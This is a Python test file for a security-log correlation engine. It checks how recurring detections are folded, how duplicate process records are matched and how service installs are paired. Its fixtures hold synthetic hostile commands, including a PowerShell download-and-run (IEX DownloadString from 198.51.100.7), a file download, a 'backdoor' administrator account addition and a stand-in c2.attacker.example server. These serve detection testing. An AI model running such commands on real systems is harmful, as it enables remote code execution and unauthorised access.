"""Night review (2026-12-15) of the routine folds and the one-record-one-row checks.

  2/8  a routine's object keeps its semantic arguments (account, group, server, address):
       a one-day change of account inside a 60-day routine is its own row, and a folded
       row keeps every member event (no 50-entity cap).
  3    two process starts in one second with one image are one record only when Windows
       says so: different record ids or PIDs are two, and a missing command line is
       unknown, never a match.
  7    a recurring row kept high (it starts mid-way) still makes a burst around it high.
  9    a "log start" later than the routine's first run judges nothing, and early
       presence never lowers a routine whose command is harmful.
  13   service-install pairing compares only opposite-channel rows within the window.

Synthetic hosts, users and paths only.
"""
import datetime
import os
import sys
import time
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate  # noqa: E402
from services.fusion.schema import Entity, Finding, FusionGraph  # noqa: E402
from test_fusion_routine_folds import (HAY, ROUTINE, WIN, at, burst_rows, fuse, hay,  # noqa: E402
                                       other, titled)

SEC = "Security"


def proc_row(title, ts, cmd, proc, h=1, level="medium", rec=1, pid=None):
    det = (f"Cmdline: {cmd} ¦ " if cmd else "") + f"Proc: {proc}" + (f" ¦ PID: {pid}" if pid else "")
    return hay(title, ts, det, h=h, level=level, rec=rec, eid=4688, channel=SEC)


def events_with(g, text):
    return {e.id for e in g.by_type("event") if text in str((e.attrs or {}).get("details") or "")}


def rows_holding(g, eids):
    return [f for f in g.findings if eids & set(f.entity_ids or [])]


class SemanticArguments(unittest.TestCase):                                   # 2 / 8
    def ev(self, cmd, rec_host="WS01"):
        return Entity(id="e", type="event", label="x",
                      attrs={"details": "", "recorded_host": rec_host, "ev_cmdline": cmd})

    def test_accounts_servers_and_addresses_are_not_blanked(self):
        o = lambda c, h="WS01": correlate._routine_object(self.ev(c, h))  # noqa: E731
        self.assertNotEqual(o('net localgroup "Administrators" "helpdesk" /add'),
                            o('net localgroup "Administrators" "backdoor" /add'))
        self.assertNotEqual(o('cli.exe setVariable Server "mgmt.corp.example"'),
                            o('cli.exe setVariable Server "c2.attacker.example"'))
        self.assertNotEqual(o('powershell.exe Invoke-WebRequest -Uri "198.51.100.7"'),
                            o('powershell.exe Invoke-WebRequest -Uri "203.0.113.9"'))
        self.assertNotEqual(o("net user svc01 /add"), o("net user svc02 /add"))
        # what varies per run is still blanked: the host's own name, PIDs, times, temp names
        self.assertEqual(o(r"cmd /c \\WS01\share\x.bat /u:WS01$ -pid 4410", "WS01"),
                         o(r"cmd /c \\WS02\share\x.bat /u:WS02$ -pid 5120", "WS02"))
        self.assertEqual(o(r"powershell.exe -File C:\Windows\Temp\run1207.ps1 -At 2026-03-01T02:00:00"),
                         o(r"powershell.exe -File C:\Windows\Temp\run9914.ps1 -At 2026-03-02T02:00:00"))
        # the host's own domain, quoted, is the empty value; another domain is not
        self.assertEqual(o('cli.exe setVariable DomainList ""', "WS01.corp.example"),
                         o('cli.exe setVariable DomainList "corp.example"', "WS02.corp.example"))
        self.assertNotEqual(o('cli.exe setVariable DomainList ""', "WS01.corp.example"),
                            o('cli.exe setVariable DomainList "evil.example"', "WS02.corp.example"))
        # a SID in a command is a user's hive, per user like the profile folder
        self.assertEqual(o(r"powershell.exe -c $k = $h.OpenSubKey('S-1-5-21-1111111111-2222222222-3333333333-1105\Software\Agent')"),
                         o(r"powershell.exe -c $k = $h.OpenSubKey('S-1-5-21-1111111111-2222222222-3333333333-1342\Software\Agent')"))

    def test_a_one_day_change_of_account_inside_a_routine_is_its_own_row(self):
        rule = "Local Group Membership Change Via Net"
        cmd = 'C:\\Windows\\System32\\net.exe localgroup "Administrators" "{}" /add'
        rows = [proc_row(rule, at(d, 9), cmd.format("helpdesk"), r"C:\Windows\System32\net.exe",
                         rec=1000 + d, pid=400 + d) for d in range(1, 60)]
        rows.append(proc_row(rule, at(60, 9), cmd.format("backdoor"), r"C:\Windows\System32\net.exe",
                             rec=1060, pid=999))
        g = fuse({HAY: rows + [other(1, 1)]})
        bad = events_with(g, '"backdoor"')
        self.assertTrue(bad)
        (row,) = rows_holding(g, bad)
        self.assertFalse(row.recurring, row.title)
        self.assertEqual("medium", row.severity)
        # the folded routine keeps EVERY member event, not the first 50
        (fold,) = [f for f in titled(g, rule) if f.recurring]
        self.assertLessEqual(events_with(g, '"helpdesk"'), set(fold.entity_ids))
        self.assertEqual(59, len(events_with(g, '"helpdesk"') & set(fold.entity_ids)))


class TwinNeedsTheSameRecord(unittest.TestCase):                              # 3
    PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"

    def test_different_record_ids_and_pids_are_two_process_starts(self):
        cmd = f"{self.PS} -NoProfile -c Get-Process"
        g = fuse({HAY: [proc_row("Generic Suspicious Process", at(1, 10), cmd, self.PS, level="high", rec=101, pid=4400),
                        proc_row("LSASS Access From Script", at(1, 10), cmd, self.PS, rec=102, pid=4410)]})
        self.assertTrue(titled(g, "LSASS Access From Script"), [f.title for f in g.findings])

    def test_a_missing_command_line_is_unknown_not_a_match(self):
        dl = f"{self.PS} -c (New-Object Net.WebClient).DownloadFile('http://198.51.100.7/b.exe','C:\\Users\\Public\\b.exe')"
        g = fuse({HAY: [proc_row("Interpreter Started By WMI", at(1, 10), "", self.PS, level="high", rec=101),
                        proc_row("Suspicious PowerShell Download", at(1, 10), dl, self.PS, rec=102)]})
        self.assertTrue(rows_holding(g, events_with(g, "DownloadFile")), [f.title for f in g.findings])

    def test_one_record_seen_twice_is_still_one_row(self):
        cmd = f"{self.PS} -NoProfile -c Get-Process"
        g = fuse({HAY: [proc_row("Generic Suspicious Process", at(1, 10), cmd, self.PS, level="high", rec=101, pid=4400),
                        proc_row("Another Medium Rule", at(1, 10), cmd, self.PS, rec=101, pid=4400)]})
        self.assertFalse(titled(g, "SIGMA: Another Medium Rule"), [f.title for f in g.findings])


class RecurringHighKeepsItsBurstHigh(unittest.TestCase):                      # 7
    def test_a_burst_around_a_recurring_row_that_stayed_high_stays_high(self):
        cmd = r"Cmdline: powershell.exe -ExecutionPolicy Bypass -File C:\Users\Public\Libraries\upd.ps1 ¦ Proc: C:\Windows\System32\powershell.exe"
        rows = [hay(ROUTINE, at(d, 2), cmd, rec=5000 + d) for d in (5, 6, 7, 8)]
        g = fuse({HAY: rows + burst_rows(1, 6) + [other(1, 1)]}, window=WIN)
        (r,) = titled(g, ROUTINE)
        self.assertEqual(("high", None), (r.severity, r.lowered_by), r.summary)
        self.assertTrue(r.recurring)
        (b,) = [f for f in g.findings if f.title.startswith("Burst of")]
        self.assertEqual("high", b.severity, b.summary)
        self.assertIsNone(b.lowered_by)


DAILY = "Schtasks Creation Or Modification With SYSTEM Privileges"


def task_rows(days, tr):
    return [hay(DAILY, at(d, 3), f"Cmdline: schtasks.exe /Create /RU SYSTEM /SC DAILY /TN Upd /TR {tr}",
                rec=3000 + d) for d in days]


class LogStartMustPrecede(unittest.TestCase):                                 # 9
    def test_a_log_start_after_the_routine_began_judges_nothing(self):
        g = fuse({HAY: task_rows(range(1, 5), r"C:\Users\Public\a.exe") + [other(1, 10)]})
        (f,) = titled(g, DAILY)
        self.assertIn("recurring daily", f.title)
        self.assertEqual(("high", None), (f.severity, f.lowered_by), f.summary)
        self.assertNotIn("from the start", f.summary)

    def test_early_presence_does_not_lower_a_harmful_command(self):
        tr = r"powershell.exe -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"
        g = fuse({HAY: task_rows(range(1, 6), tr) + [other(1, 1)]})
        (f,) = [x for x in titled(g, DAILY) if x.recurring]
        self.assertEqual("high", f.severity, f.summary)
        self.assertIn("downloads and runs code", f.summary)

    def test_a_generic_routine_from_the_start_is_still_lowered(self):
        g = fuse({HAY: task_rows(range(1, 6), r"C:\Program Files\Agent\a.exe") + [other(1, 1)]})
        (f,) = titled(g, DAILY)
        self.assertEqual(("medium", "routine-from-log-start"), (f.severity, f.lowered_by["rule"]))


class ServicePairing(unittest.TestCase):                                      # 13
    A = "asset:endpoint:C.1"

    def graph(self, rows):
        """rows: [(seconds after t0, 0 = System 7045 / 1 = Security 4697)]"""
        g = FusionGraph(case_id="c")
        g.upsert(Entity(id=self.A, type="asset", label="WS01"))
        t0 = datetime.datetime(2026, 3, 1, tzinfo=datetime.timezone.utc)
        for i, (sec, kind) in enumerate(rows):
            ts = (t0 + datetime.timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%SZ")
            ch, eid = (("system", "7045"), ("security", "4697"))[kind]
            g.upsert(Entity(id=f"e{i}", type="event", label=f"r{i}", severity="high", first_seen=ts,
                            attrs={"_assets": [self.A], "channel": ch, "eid_num": eid, "win_ids": [f"w{i}"],
                                   "details": r"Svc: Upd ¦ Path: C:\x\upd.exe"}))
            g.add_finding(Finding(id=f"f{i}", title=f"Rule {kind} on WS01", severity="high", confidence="medium",
                                  summary="", entity_ids=[f"e{i}"], asset_ids=[self.A], ts=ts, kind="single"))
        correlate._group_simultaneous_detections(g, {f.id: (self.A, "") for f in g.findings})
        return g

    def test_each_install_pairs_with_its_nearest_partner(self):
        # two installs 30 s apart, each logged 7045 + 4697 in one second
        g = self.graph([(0, 0), (0, 1), (30, 0), (30, 1)])
        self.assertEqual(2, len(g.findings))
        self.assertTrue(all("(+1 related)" in f.title for f in g.findings))

    def test_two_equally_near_partners_are_ambiguous(self):
        g = self.graph([(0, 1), (60, 0), (120, 1)])
        self.assertEqual(3, len(g.findings))

    def test_hourly_installs_scale(self):
        t = time.perf_counter()
        g = self.graph([(i // 2 * 3600, i % 2) for i in range(4000)])
        self.assertLess(time.perf_counter() - t, 10.0)
        self.assertEqual(2000, len(g.findings))


if __name__ == "__main__":
    unittest.main()
